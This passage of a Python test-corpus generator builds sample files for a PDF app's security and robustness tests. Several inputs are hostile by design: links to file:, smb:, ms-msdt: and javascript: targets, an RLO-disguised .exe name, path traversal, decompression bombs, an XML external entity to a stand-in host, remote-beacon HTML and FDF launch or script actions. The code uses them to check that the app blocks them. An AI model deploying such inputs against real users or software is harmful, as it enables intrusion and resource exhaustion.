           "Composite sample with thumbnail, PieceInfo, metadata, attachment, OpenAction JS, and multiple annotations.",
           "Sanitizing removes active content and hidden data while preserving web links and form values.", 1,
           ["embeddedFile", "javaScript", "openAction"]),
    Sample("malicious/annotations-action.pdf", malicious_annotations_action,
           "Source file with five app annotations and an additional highlight carrying a malicious action.",
           "Carried annotations are recreated cleanly without the malicious action; finding reported.", 1,
           ["javaScript"]),
    Sample("malicious/outline-actions.pdf", malicious_outline_actions,
           "Outline items carrying JavaScript, Launch, GoToR, URI, chained /Next, /C and /F (#440).",
           "Merged outline strips all actions, colors and styles while keeping titles and page jumps; findings reported.", 2,
           ["javaScript", "launch", "remoteGoTo"]),
    Sample("malicious/attachment-exe.pdf", malicious_attachment_exe,
           "An embedded file with executable name (payload.exe).",
           "App flags as dangerous type (.exe); asks extra confirmation before saving; finding reported.", 1,
           ["embeddedFile"]),
    Sample("malicious/attachment-rlo.pdf", malicious_attachment_rlo,
           "An embedded file with bidirectional override (U+202E) in its name.",
           "App strips RLO character and displays true extension; finding reported.", 1,
           ["embeddedFile"]),
    Sample("malicious/attachment-path.pdf", malicious_attachment_path,
           "An embedded file with relative path traversal in its name.",
           "App strips path segments keeping only the basename; finding reported.", 1,
           ["embeddedFile"]),
    Sample("malicious/attachment-device-name.pdf", malicious_attachment_device_name,
           "An embedded file with Windows reserved device name (CON.txt).",
           "App prefixes name with underscore (_CON.txt); finding reported.", 1,
           ["embeddedFile"]),
    Sample("malicious/attachment-size-mismatch.pdf", malicious_attachment_size_mismatch,
           "An embedded file whose declared /Params /Size (100 MB) does not match stream size.",
           "Attachment is handled safely; finding reported.", 1,
           ["embeddedFile"]),
    Sample("malicious/attachment-decompression-bomb.pdf", malicious_attachment_decompression_bomb,
           "A compressed attachment stream expanding to > 512 MiB (MAX_DOCUMENT_BYTES).",
           "Worker aborts decoding upon exceeding 512 MiB limit; no file remains; worker stays healthy; finding reported.", 1,
           ["embeddedFile"]),
    Sample("malicious/link-javascript-scheme.pdf",
           lambda: link_scheme_sample("link-javascript-scheme", b"javascript:app.alert(1)", "javascript: URI"),
           "URI link with the javascript: scheme.", "Blocked with an explanation; nothing runs.", 1),
    Sample("malicious/link-file-scheme.pdf",
           lambda: link_scheme_sample("link-file-scheme", b"file:///C:/Windows/System32/calc.exe", "file: URI"),
           "URI link with the file: scheme.", "Blocked with an explanation; nothing opens.", 1),
    Sample("malicious/link-smb-scheme.pdf",
           lambda: link_scheme_sample("link-smb-scheme", b"smb://share.example.invalid/x", "smb: URI"),
           "URI link with the smb: scheme.", "Blocked with an explanation; no SMB connection.", 1),
    Sample("malicious/link-unc-uri.pdf",
           lambda: link_scheme_sample("link-unc-uri", b"\\\\share.example.invalid\\x", "UNC path as URI"),
           "URI link whose value is a UNC path.", "Blocked with an explanation; no SMB connection.", 1),
    Sample("malicious/link-localhost-host-uri.pdf", lambda: link_scheme_sample("link-localhost-host-uri", b"file://localhost.example/share/doc.pdf", "file: URI with a localhost-prefixed host"), "URI link to file://localhost.example/... (#611).", "Blocked as a network share; no SMB connection.", 1),
    Sample("malicious/link-mailto-recipients.pdf",
           lambda: link_scheme_sample("link-mailto-recipients", b"mailto:someone@first.example;ceo@second.example",
                                      "mailto with recipients separated by ;"),
           "mailto link with two recipients separated by ';' (#610).",
           "The confirmation's site line shows first.example, second.example.", 1),
    Sample("malicious/link-ms-protocol.pdf",
           lambda: link_scheme_sample("link-ms-protocol", b"ms-msdt:/id PCWDiagnostic", "ms-msdt: URI"),
           "URI link with a Windows protocol handler scheme.", "Blocked with an explanation; nothing starts.", 1),
    Sample("malicious/link-idn-homograph.pdf",
           lambda: link_scheme_sample("link-idn-homograph", "https://\u0430pple.example.invalid/".encode("utf-8"),
                                      "IDN homograph (Cyrillic a)"),
           "https link whose host uses a Cyrillic 'а' (UTF-8 bytes).",
           "Confirmation dialog shows the punycode host and an IDN warning.", 1),
    Sample("malicious/link-rtl-override.pdf",
           lambda: link_scheme_sample("link-rtl-override", "https://example.invalid/\u202Efdp.exe".encode("utf-8"),
                                      "URL containing U+202E"),
           "https link containing a right-to-left override character.",
           "Confirmation dialog shows the control character visibly and warns.", 1),
    Sample("malicious/link-long-url.pdf",
           lambda: link_scheme_sample("link-long-url", LONG_URL, "10,000-character URL"),
           "https link with a 10,000-character URL.", "Confirmation dialog shows the whole URL (scrollable).", 1),
    Sample("malicious/link-uri-next.pdf", malicious_link_uri_next,
           "Allowed https URI link annotations whose /Next carries Launch (dict) or [JavaScript, GoTo] (array) (#795).",
           "Sanitizing keeps both web links, drops /Launch and /JavaScript from /Next, and keeps /GoTo; findings reported.", 1,
           ["javaScript", "launch"]),
    # malformed
    Sample("malformed/truncated.pdf", malformed_truncated, "multi-page-10.pdf cut at 60%.",
           "Opens with repair or reports corrupted; never crashes."),
    Sample("malformed/broken-xref.pdf", malformed_broken_xref, "Every xref offset is off by 7 bytes.",
           "Opens after repair (1 page) or reports corrupted; never crashes."),
    Sample("malformed/late-repair.pdf", malformed_late_repair,
           "The xref gives a wrong place only for the content of page 2, which is not read when opening (#958).",
           "Opens (2 pages); edits and saving keep every page, field and edit.", 2),
    Sample("malformed/late-repair-loses-page.pdf", malformed_late_repair_loses_page,
           "As late-repair.pdf, with an older page tree of one page left in the file (#958).",
           "Opens (2 pages); editing and saving are refused (damaged) and the file stays as it is.", 2),
    Sample("malformed/late-repair-loses-field.pdf", malformed_late_repair_loses_field,
           "As late-repair.pdf, with an older catalog without the form left in the file (#958).",
           "Opens (2 pages, 1 field); editing and saving are refused (damaged) and the file stays as it is.", 2),
    Sample("malformed/page-tree-cycle.pdf", malformed_page_tree_cycle, "The page tree lists itself as a kid.",
           "Reports corrupted; never hangs or crashes."),
    Sample("malformed/page-tree-parent-cycle.pdf", malformed_page_tree_parent_cycle,
           "The page tree's /Parent chain contains a cycle.",
           "Opens (2 pages); page edits are refused (corrupted); never hangs.", 2),
    Sample("malformed/page-tree-middle-parent-cycle.pdf", malformed_page_tree_middle_parent_cycle,
           "An intermediate /Pages node's /Parent points to itself while page /Parent points to the root.",
           "Opens (2 pages); page edits are refused (corrupted); never hangs.", 2),
    Sample("malformed/page-tree-shared-kids.pdf", malformed_page_tree_shared_kids,
           "Intermediate /Pages nodes share a large /Kids array.",
           "Opens (2 pages); page edits are refused (corrupted); never hangs.", 2),
    Sample("malformed/page-labels-cycle.pdf", malformed_page_labels_cycle,
           "The page labels tree's /Kids array contains a cycle.",
           "Opens (2 pages); page edits are refused (corrupted); never hangs.", 2),
    Sample("malformed/outline-cycle.pdf", malformed_outline_cycle, "Outline items whose /Next pointers form a cycle.",
           "Opens; the outline is cut at the cycle; never hangs.", 1),
    Sample("malformed/predictor-colors.pdf", malformed_predictor_colors,
           "Image stream whose FlateDecode predictor /Colors exceeds MuPDF's maximum (32).",
           "Opens (1 page); rendering fails with corrupted; worker stays running.", 1),
    Sample("malformed/huge-page-size.pdf", malformed_huge_page, "MediaBox of 1e9 x 1e9 points.",
           "Reports limit exceeded (page too large); never allocates unbounded memory."),
    Sample("malformed/deep-nesting.pdf", malformed_deep_nesting, "10,000 nested arrays in the page dictionary.",
           "Opens or reports corrupted; no stack overflow."),
    Sample("malformed/no-pages.pdf", malformed_no_pages, "Structurally valid document with zero pages.",
           "Reports corrupted (a document needs at least one page)."),
    Sample("malformed/jpx-tile-parts-beyond-tlm.pdf", malformed_jpx_tile_parts_beyond_tlm,
           "A JPEG 2000 image with more tile-parts than listed in the TLM marker (Issue #539, #554).",
           "Opens and renders without crashing or leaking memory; worker stays healthy.", 1),
    Sample("malformed/metadata-non-ascii-dates.pdf", malformed_metadata_non_ascii_dates,
           "Info dates with a UTF-16 CJK date and a PDFDocEncoding e-acute (#627).",
           "Opens (1 page); document properties show the title and '-' for both dates; the worker keeps running.",
           1, text=["Dates with non-ASCII characters"]),
    Sample("malformed/tiling-pattern-large-tile.pdf", malformed_tiling_pattern_large_tile,
           "A tiling pattern whose tile is as large as the page, repeated every 0.1 point (#550).",
           "Opens (1 page); rendering at scale 1 fails at once with limit exceeded instead of running into the "
           "render timeout; the worker stays running.", 1),
    Sample("malformed/tiling-pattern-blend.pdf", malformed_tiling_pattern_blend,
           "A 1-point tiling pattern repeated every 0.001 point, with a blend mode in its resources, so MuPDF "
           "runs its content once per repeat (#550).",
           "Opens (1 page); rendering fails at once with limit exceeded instead of running into the render "
           "timeout; the worker stays running.", 1),
    Sample("malformed/form-kids-parent-cycle.pdf", malformed_form_kids_parent_cycle,
           "AcroForm where /Kids and /Parent form a cycle (B7-05, #687, ADR 0030).",
           "Opens (1 page); form field edits reject the cycle without hanging or panicking.", 1),
    Sample("malformed/form-fields-not-array.pdf", malformed_form_fields_not_array,
           "AcroForm whose /Fields entry is an integer instead of an array (B7-05, #687, ADR 0030).",
           "Opens (1 page); form field edits reject cleanly without modifying the document.", 1),
    Sample("malformed/form-orphan-widget.pdf", malformed_form_orphan_widget,
           "Widget annotation on page /Annots that is missing from /AcroForm /Fields (B7-05, #687, ADR 0030).",
           "Opens (1 page); form field edits handle or reject the orphan widget safely.", 1),
    Sample("malformed/form-dotted-and-duplicate-names.pdf", malformed_form_dotted_and_duplicate_names,
           "AcroForm with dotted (/T containing '.') and duplicate field names (B7-05, #687, ADR 0030).",
           "Opens (1 page); adding duplicate names is rejected and existing fields do not panic.", 1),
    Sample("malformed/structure-elements-without-parent.pdf", malformed_structure_elements_without_parent,
           "A tagged page whose parent tree lists two structure elements without /P (#963).",
           "Opens; 1 page. MuPDF links the elements to the root of the structure tree without leaking memory; "
           "the fuzz job runs this file under LeakSanitizer.", 1,
           text=["Linked paragraph", "First paragraph without a parent"]),
    Sample("malformed/not-a-pdf.pdf", lambda: b"This is a plain text file with a .pdf extension.\n",
           "Text file named .pdf.", "Reports not a PDF."),
    Sample("malformed/empty.pdf", lambda: b"", "Zero bytes.", "Reports not a PDF or corrupted."),
]

ON_DEMAND = [
    ("large/output/large-1000-pages.pdf", large_1000_pages,
     "About 200 MB: 1000 pages with a 256 x 256 RGB image and searchable text each (MVP-07, MVP-10).",
     "Opens; memory stays bounded while scrolling; 'needle-0500' finds one hit on page 500.", 1000),
    ("large/output/large-2000-pages.pdf", large_2000_pages,
     "About 300 MB: 2000 pages with a 224 x 224 RGB image and searchable text each (B4-10, Issue #418).",
     "Opens; memory stays bounded while scrolling; 'needle-1000' finds one hit on page 1000; 'privacy' finds 2000 hits.", 2000),
    ("large/output/large-text-1000-pages.pdf", large_text_1000_pages,
     "About 4 MB: 1000 pages with about 40 lines of mixed English and Chinese text each (MVP-10, Issue #242).",
     "Opens; fast text search benchmarking with memory caching; 'needle-0500' finds one hit on page 500.", 1000),
    ("large/output/outline-100k-items.pdf", outline_100k,
     "100,000 outline items (MVP-09).", "Outline truncated at the limit and flagged; no hang.", 1),
    ("large/output/large-a0-poster.pdf", large_a0_poster,
     "About 6 MB: one A0 page (2384 x 3370 pt) with a photo, a detailed chart and small text (B3-09).",
     "Opens; at 200% the page is drawn within the raster limit and memory stays bounded.", 1),
]


def check_structure(data: bytes) -> None:
    """Verifies that every in-use xref entry points at its `N 0 obj` header."""
    xref_at = int(data[data.rindex(b"startxref") + 10:].split()[0])
    lines = data[xref_at:].split(b"\n")
    count = int(lines[1].split()[1])
    for num in range(1, count):
        offset = int(lines[2 + num][:10])
        header = f"{num} 0 obj".encode("latin-1")
        if data[offset:offset + len(header)] != header:
            raise AssertionError(f"object {num}: xref offset {offset} does not point at its header")


# Pictures, not PDFs: listed under "images" in the manifest, apart from the documents.
IMAGE_SAMPLES = [
    ("images/stamp-exif.jpg", stamp_jpeg_with_exif,
     f"A 64 x 32 JPEG (a red and a blue half and a green stripe) with EXIF: the camera make '{PRIVATE_MAKE}', "
     f"the model '{PRIVATE_MODEL}', the time '{PRIVATE_TIME}' and a GPS position.",
     "Becomes a stamp whose PDF has the picture and none of the EXIF (B2-08)."),
    ("images/stamp-metadata.png", stamp_png_with_metadata,
     f"A 64 x 32 RGBA PNG (its top left corner see-through) with tEXt chunks ('{PRIVATE_AUTHOR_NAME}', "
     f"'{PRIVATE_MODEL}'), an eXIf chunk with a GPS position and a pHYs chunk.",
     "Becomes a stamp with its corner still see-through, and none of the metadata (B2-08)."),
    ("images/stamp-huge-dimensions.png", stamp_png_huge,
     "A PNG that says it is 60000 x 60000 pixels, in 116 bytes.",
     "Refused before any pixel is decoded (B2-08)."),
    ("images/scan-a4-300dpi-exif.jpg", lambda: fast_scan_jpeg_with_exif(2480, 3504, 300),
     f"A 2480 x 3504 (A4 at 300 dpi) JPEG with JFIF 300 dpi and camera EXIF ('{PRIVATE_MAKE}', "
     f"'{PRIVATE_MODEL}', '{PRIVATE_TIME}', GPS) (#689).",
     "Becomes an A4 PDF page (~595 x 841 pt) with no EXIF and no /Info dictionary."),
    ("images/scan-a4-600dpi-exif.jpg", lambda: fast_scan_jpeg_with_exif(4960, 7016, 600),
     f"A 4960 x 7016 (A4 at 600 dpi, ~34.8 MP) JPEG with JFIF 600 dpi and camera EXIF (#689).",
     "Becomes an A4 PDF page (~595 x 842 pt) within MAX_PIXELS (not blocked by MAX_RASTER_PIXELS) with no EXIF."),
    ("images/scan-a4-300dpi.tif", lambda: scan_tiff_packbits(2480, 3508, 300),
     f"A 2480 x 3508 (A4 at 300 dpi) PackBits-compressed RGB TIFF with private tags ('{PRIVATE_MAKE}', "
     f"'{PRIVATE_AUTHOR_NAME}') (#689).",
     "Becomes an A4 PDF page (~595 x 842 pt), Flate-compressed, with no TIFF metadata or /Info."),
    ("images/scan-a4-600dpi.tif", lambda: scan_tiff_packbits(4961, 7016, 600, monochrome=True),
     "A 4961 x 7016 (A4 at 600 dpi, ~34.8 MP) PackBits-compressed 1-bpp TIFF with private tags (#689).",
     "Becomes an A4 PDF page (~595 x 842 pt) without tripping MAX_RASTER_PIXELS, with no TIFF metadata."),
    ("images/scan-1bpp-300dpi.bmp", lambda: scan_bmp(600, 850, 1, 300),
     "A 600 x 850 1-bpp monochrome Windows BMP at 300 dpi (#689).",
     "Becomes a 144 x 204 pt PDF page with no /Info dictionary."),
    ("images/scan-8bpp-300dpi.bmp", lambda: scan_bmp(400, 600, 8, 300),
     "A 400 x 600 8-bpp grayscale Windows BMP at 300 dpi (#689).",
     "Becomes a 96 x 144 pt PDF page with no /Info dictionary."),
    ("images/scan-24bpp-300dpi.bmp", lambda: scan_bmp(200, 600, 24, 300),
     "A 200 x 600 24-bpp color Windows BMP at 300 dpi (#689).",
     "Becomes a 48 x 144 pt PDF page with no /Info dictionary."),
    ("images/scan-1bpp-600dpi.bmp", lambda: scan_bmp(1200, 1700, 1, 600),
     "A 1200 x 1700 1-bpp monochrome Windows BMP at 600 dpi (#689).",
     "Becomes a 144 x 204 pt PDF page with no /Info dictionary."),
    ("images/scan-corrupt.jpg", scan_corrupt_jpeg,
     "A truncated malformed JPEG header (#689).",
     "Rejected with an error while the scan worker stays alive for subsequent pages."),
]


# --------------------------------------------------------------------------- sources (B3-03)
# Files the app makes a PDF of: a text, a web page, an SVG picture, an EPUB, an XPS file and the
# three Office kinds. Each says something that can be looked for in the PDF; the web page also
# names what it must not load or run, and the Office file and the book name an author the PDF
# must not carry.


def zip_archive(entries: list[tuple[str, int, bytes, int, int]]) -> bytes:
    """A ZIP archive of `entries` (name, method, bytes as stored, CRC-32, size once unpacked),
    dated the first day the format can say."""
    out = bytearray()
    directory = bytearray()
    for name, method, data, crc, size in entries:
        raw = name.encode("utf-8")
        offset = len(out)
        out += struct.pack("<IHHHHHIIIHH", 0x04034B50, 20, 0, method, 0, 0x21, crc, len(data), size, len(raw), 0)
        out += raw + data
        directory += struct.pack(
            "<IHHHHHHIIIHHHHHII", 0x02014B50, 20, 20, 0, method, 0, 0x21, crc, len(data), size, len(raw),
            0, 0, 0, 0, 0, offset)
        directory += raw
    start = len(out)
    out += directory
    out += struct.pack("<IHHHHIIH", 0x06054B50, 0, 0, len(entries), len(entries), len(directory), start, 0)
    return bytes(out)


def stored_zip(files: list[tuple[str, bytes]]) -> bytes:
    """A ZIP archive of `files`, stored as they are."""
    return zip_archive([(name, 0, data, zlib.crc32(data) & 0xFFFFFFFF, len(data)) for name, data in files])


XML = '<?xml version="1.0" encoding="UTF-8"?>'
OPC = "http://schemas.openxmlformats.org/package/2006/relationships"
OFFICE_REL = "http://schemas.openxmlformats.org/officeDocument/2006/relationships"


def source_text() -> bytes:
    return "Hello text file\n\n這是一份純文字檔。\nIt has two paragraphs and some 中文.\n".encode("utf-8")


def source_html() -> bytes:
    return (
        '<!DOCTYPE html><html><head><meta charset="utf-8"><title>A title</title>'
        '<link rel="stylesheet" href="https://beacon.example.invalid/a.css">'
        '<script src="https://beacon.example.invalid/a.js"></script>'
        '<script>document.write("SCRIPT RAN")</script></head>'
        '<body style="background-image:url(file:///C:/Windows/win.ini)"><h1>Web page heading</h1>'
        "<p>Hello <b>world</b>, 你好.</p>"
        '<img src="http://beacon.example.invalid/x.png" alt="remote picture">'
        '<iframe src="file:///C:/Windows/win.ini"></iframe></body></html>'
    ).encode("utf-8")


def source_svg() -> bytes:
    return (
        '<svg xmlns="http://www.w3.org/2000/svg" width="300" height="150">'
        '<rect width="300" height="150" fill="#cde"/>'
        '<text x="20" y="80" font-size="24">Hello SVG</text></svg>'
    ).encode("utf-8")


def source_epub() -> bytes:
    return stored_zip([
        ("mimetype", b"application/epub+zip"),
        ("META-INF/container.xml", (
            XML + '<container version="1.0" xmlns="urn:oasis:names:tc:opendocument:xmlns:container"><rootfiles>'
            '<rootfile full-path="content.opf" media-type="application/oebps-package+xml"/></rootfiles></container>'
        ).encode()),
        ("content.opf", (
            XML + '<package xmlns="http://www.idpf.org/2007/opf" version="2.0" unique-identifier="id">'
            '<metadata xmlns:dc="http://purl.org/dc/elements/1.1/"><dc:title>Sample</dc:title>'
            f"<dc:creator>{PRIVATE_AUTHOR_NAME}</dc:creator>"
            '<dc:identifier id="id">x</dc:identifier><dc:language>en</dc:language></metadata>'
            '<manifest><item id="c1" href="chapter1.xhtml" media-type="application/xhtml+xml"/></manifest>'
            '<spine><itemref idref="c1"/></spine></package>'
        ).encode()),
        ("chapter1.xhtml", (
            '<html xmlns="http://www.w3.org/1999/xhtml"><head><title>c</title></head>'
            "<body><h1>Chapter one</h1><p>The book's first words.</p></body></html>"
        ).encode()),
    ])


def source_xps() -> bytes:
    xps = "http://schemas.microsoft.com/xps/2005/06"
    return stored_zip([
        ("[Content_Types].xml", (
            XML + '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
            '<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>'
            '<Default Extension="fdseq" ContentType="application/vnd.ms-package.xps-fixeddocumentsequence+xml"/>'
            '<Default Extension="fdoc" ContentType="application/vnd.ms-package.xps-fixeddocument+xml"/>'
            '<Default Extension="fpage" ContentType="application/vnd.ms-package.xps-fixedpage+xml"/></Types>'
        ).encode()),
        ("_rels/.rels", (
            XML + f'<Relationships xmlns="{OPC}"><Relationship Id="R1" '
            f'Type="{xps}/fixedrepresentation" Target="FixedDocumentSequence.fdseq"/></Relationships>'
        ).encode()),
        ("FixedDocumentSequence.fdseq", (
            XML + f'<FixedDocumentSequence xmlns="{xps}"><DocumentReference Source="Documents/1/FixedDocument.fdoc"/>'
            "</FixedDocumentSequence>"
        ).encode()),
        ("Documents/1/FixedDocument.fdoc", (
            XML + f'<FixedDocument xmlns="{xps}"><PageContent Source="Pages/1.fpage"/></FixedDocument>'
        ).encode()),
        ("Documents/1/Pages/1.fpage", (
            XML + f'<FixedPage xmlns="{xps}" Width="816" Height="1056" xml:lang="en-US">'
            '<Path Fill="#FFFF0000" Data="M 96,96 L 400,96 L 400,300 L 96,300 Z"/></FixedPage>'
        ).encode()),
    ])


WORD = "http://schemas.openxmlformats.org/wordprocessingml/2006/main"


def docx_parts() -> list[tuple[str, bytes]]:
    """The parts of the sample Word file other than its text."""
    return [
        ("[Content_Types].xml", (
            XML + '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
            '<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>'
            '<Default Extension="xml" ContentType="application/xml"/>'
            '<Override PartName="/word/document.xml" '
            'ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/>'
            '<Override PartName="/docProps/core.xml" '
            'ContentType="application/vnd.openxmlformats-package.core-properties+xml"/></Types>'
        ).encode()),
        ("_rels/.rels", (
            XML + f'<Relationships xmlns="{OPC}"><Relationship Id="rId1" Type="{OFFICE_REL}/officeDocument" '
            'Target="word/document.xml"/><Relationship Id="rId2" '
            'Type="http://schemas.openxmlformats.org/package/2006/relationships/metadata/core-properties" '
            'Target="docProps/core.xml"/></Relationships>'
        ).encode()),
        ("docProps/core.xml", (
            XML + '<cp:coreProperties xmlns:cp="http://schemas.openxmlformats.org/package/2006/metadata/core-properties" '
            'xmlns:dc="http://purl.org/dc/elements/1.1/"><dc:title>Private title</dc:title>'
            f"<dc:creator>{PRIVATE_AUTHOR_NAME}</dc:creator></cp:coreProperties>"
        ).encode()),
        ("word/_rels/document.xml.rels", (XML + f'<Relationships xmlns="{OPC}"/>').encode()),
    ]


def source_docx() -> bytes:
    return stored_zip(docx_parts() + [("word/document.xml", (
        XML + f'<w:document xmlns:w="{WORD}"><w:body>'
        "<w:p><w:r><w:t>First paragraph of the letter.</w:t></w:r></w:p>"
        "<w:p><w:r><w:t>Second paragraph 隱私.</w:t></w:r></w:p></w:body></w:document>"
    ).encode())])


# What the document part of the bomb says its size is: 3.5 GiB, as much as the field holds.
BOMB_SIZE = 0xE0000000


def source_docx_bomb() -> bytes:
    """A Word file whose text part says it is 3.5 GiB when unpacked, in a few hundred bytes: a
    reader that makes room for the size it is told asks for that much."""
    text = (XML + f'<w:document xmlns:w="{WORD}"><w:body><w:p><w:r><w:t>Small, really.</w:t></w:r></w:p>'
            "</w:body></w:document>").encode()
    packed = b"" + struct.pack("<HH", len(text), len(text) ^ 0xFFFF) + text  # one stored block
    entries = [(name, 0, data, zlib.crc32(data) & 0xFFFFFFFF, len(data)) for name, data in docx_parts()]
    entries.append(("word/document.xml", 8, packed, zlib.crc32(text) & 0xFFFFFFFF, BOMB_SIZE))
    return zip_archive(entries)


def source_xlsx() -> bytes:
    sheet = "http://schemas.openxmlformats.org/spreadsheetml/2006/main"
    return stored_zip([
        ("[Content_Types].xml", (
            XML + '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
            '<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>'
            '<Default Extension="xml" ContentType="application/xml"/>'
            '<Override PartName="/xl/workbook.xml" '
            'ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml"/></Types>'
        ).encode()),
        ("_rels/.rels", (
            XML + f'<Relationships xmlns="{OPC}"><Relationship Id="rId1" Type="{OFFICE_REL}/officeDocument" '
            'Target="xl/workbook.xml"/></Relationships>'
        ).encode()),
        ("xl/workbook.xml", (
            XML + f'<workbook xmlns="{sheet}" xmlns:r="{OFFICE_REL}"><sheets>'
            '<sheet name="Sheet1" sheetId="1" r:id="rId1"/></sheets></workbook>'
        ).encode()),
        ("xl/_rels/workbook.xml.rels", (
            XML + f'<Relationships xmlns="{OPC}"><Relationship Id="rId1" Type="{OFFICE_REL}/worksheet" '
            f'Target="worksheets/sheet1.xml"/><Relationship Id="rId2" Type="{OFFICE_REL}/sharedStrings" '
            'Target="sharedStrings.xml"/></Relationships>'
        ).encode()),
        ("xl/worksheets/sheet1.xml", (
            XML + f'<worksheet xmlns="{sheet}"><sheetData><row r="1"><c r="A1" t="s"><v>0</v></c>'
            '<c r="B1"><v>4242</v></c></row></sheetData></worksheet>'
        ).encode()),
        ("xl/sharedStrings.xml", (
            XML + f'<sst xmlns="{sheet}" count="1" uniqueCount="1"><si><t>Alpha cell</t></si></sst>'
        ).encode()),
    ])


def source_pptx() -> bytes:
    pres = "http://schemas.openxmlformats.org/presentationml/2006/main"
    draw = "http://schemas.openxmlformats.org/drawingml/2006/main"
    return stored_zip([
        ("[Content_Types].xml", (
            XML + '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
            '<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>'
            '<Default Extension="xml" ContentType="application/xml"/>'
            '<Override PartName="/ppt/presentation.xml" '
            'ContentType="application/vnd.openxmlformats-officedocument.presentationml.presentation.main+xml"/></Types>'
        ).encode()),
        ("_rels/.rels", (
            XML + f'<Relationships xmlns="{OPC}"><Relationship Id="rId1" Type="{OFFICE_REL}/officeDocument" '
            'Target="ppt/presentation.xml"/></Relationships>'
        ).encode()),
        ("ppt/presentation.xml", (
            XML + f'<p:presentation xmlns:a="{draw}" xmlns:r="{OFFICE_REL}" xmlns:p="{pres}">'
            '<p:sldIdLst><p:sldId id="256" r:id="rId1"/></p:sldIdLst><p:sldSz cx="9144000" cy="6858000"/>'
            "</p:presentation>"
        ).encode()),
        ("ppt/_rels/presentation.xml.rels", (
            XML + f'<Relationships xmlns="{OPC}"><Relationship Id="rId1" Type="{OFFICE_REL}/slide" '
            'Target="slides/slide1.xml"/></Relationships>'
        ).encode()),
        ("ppt/slides/slide1.xml", (
            XML + f'<p:sld xmlns:a="{draw}" xmlns:r="{OFFICE_REL}" xmlns:p="{pres}"><p:cSld><p:spTree>'
            '<p:nvGrpSpPr><p:cNvPr id="1" name=""/><p:cNvGrpSpPr/><p:nvPr/></p:nvGrpSpPr><p:grpSpPr/>'
            '<p:sp><p:nvSpPr><p:cNvPr id="2" name="Title"/><p:cNvSpPr/><p:nvPr/></p:nvSpPr><p:spPr/>'
            "<p:txBody><a:bodyPr/><a:p><a:r><a:t>Slide title text</a:t></a:r></a:p></p:txBody></p:sp>"
            "</p:spTree></p:cSld></p:sld>"
        ).encode()),
    ])


# Certificate files for signing (B3-06, ADR 0020), not PDFs: listed under "certificates" in the
# manifest. Every one holds the corpus's test key, under TEST_PFX_PASSWORD.
CERTIFICATE_SAMPLES = [
    ("certificates/signer.pfx", certificate_signer,
     f"The test key and its self-signed certificate (CN={SIGNER_NAME}, valid 2026 to 2036, for signing), "
     f"password '{TEST_PFX_PASSWORD}'.",
     "Signs a document: the copy's signature is valid, its signer not trusted (B3-06)."),
    ("certificates/expired.pfx", certificate_expired,
     f"The test key with a certificate that was valid in 2020 only (CN={EXPIRED_SIGNER_NAME}), "
     f"password '{TEST_PFX_PASSWORD}'.",
     "Refused for signing: the certificate has expired (B3-06)."),
    ("certificates/encryption-only.pfx", certificate_encryption_only,
     f"The test key with a certificate whose key usage is key encipherment only (CN={ENCRYPTION_ONLY_NAME}), "
     f"password '{TEST_PFX_PASSWORD}'.",
     "Refused for signing: the certificate is not for signatures (B3-06)."),
]


# --------------------------------------------------------------------------- form data


def fdf_file(fields: str, *, extra: str = "", more: str = "", trailer: str = "") -> bytes:
    """An FDF file as Acrobat lays one out: a comment of high bytes, one object, a trailer."""
    return (
        b"%FDF-1.2\n%\xe2\xe3\xcf\xd3\n"
        + f"1 0 obj\n<< /FDF << /F (form-data-export.pdf) {extra}/Fields [ {fields} ] >> >>\nendobj\n"
          f"{more}trailer\n<< /Root 1 0 R {trailer}>>\n%%EOF\n".encode("latin-1")
    )


def xfdf_file(fields: str, *, head: str = "", rest: str = "") -> bytes:
    return (
        f'<?xml version="1.0" encoding="UTF-8"?>\n{head}'
        '<xfdf xmlns="http://ns.adobe.com/xfdf/" xml:space="preserve">\n'
        f'<f href="form-data-export.pdf"/>\n<fields>\n{fields}\n</fields>\n{rest}</xfdf>\n'
    ).encode("utf-8")


def xml_data_file(fields: str, *, head: str = "") -> bytes:
    return (
        f'<?xml version="1.0" encoding="UTF-8"?>\n{head}'
        f'<fields xmlns:xfdf="http://ns.adobe.com/xfdf-transition/">{fields}</fields>\n'
    ).encode("utf-8")


FDF_NAME = "<< /T (name) /V (New name) >>"
XFDF_NAME = '<field name="name"><value>New name</value></field>'
FORM_DATA_PERSON = "申請人"

FORM_DATA_PDF_DOC = (
    "<< /T (name) /V (caf\\351 \\200 \\(one\\) (two)) >> "
    f"<< /T {utf16_hex(FORM_DATA_PERSON)} /Kids [ 2 0 R << /T (1st addr/zip) /V {utf16_hex('100')} >> ] >> "
    "<< /T (agree) /V /Off >> << /T (size) /V /Large >> << /T (country) /V (JP) >>"
)

DOCTYPE = "<!DOCTYPE xfdf>\n"
EXTERNAL_ENTITY = (
    '<!DOCTYPE fields [ <!ENTITY remote SYSTEM "https://beacon.example.invalid/x"> ]>\n'
)

# Form data to fill in `benign/form-data-export.pdf` with (#905, ADR 0042), not PDFs: listed under
# "formData" in the manifest. `refused` is the reason the import gives (`FormDataRefusalReason`),
# or None for a file it takes.
FORM_DATA_SAMPLES = [
    ("form-data/fields.fdf", None,
     lambda: fdf_file(FORM_DATA_PDF_DOC,
                      more=f"2 0 obj\n<< /T {utf16_hex('姓名')} /V {utf16_hex('陳小華')} >>\nendobj\n"),
     "FDF with escaped PDFDocEncoding, UTF-16 hexadecimal strings, a field that is an object of its own, "
     "and states written as names."),
    ("form-data/active-content.fdf", None,
     lambda: fdf_file(
         FDF_NAME[:-3] + " /A << /S /Launch /F (does-not-exist.example.exe) >>"
         " /AA << /K << /S /JavaScript /JS (app.alert\\(1\\)) >> >> >>",
         extra="/JavaScript << /Doc [ (x) (app.alert\\(1\\)) ] >> /EmbeddedFDFs [ (x.fdf) ] /Pages [ ] "),
     "FDF that also declares scripts, a launch action, embedded files and pages: none is read, all "
     "five are counted."),
    ("form-data/annotations.xfdf", None,
     lambda: xfdf_file(
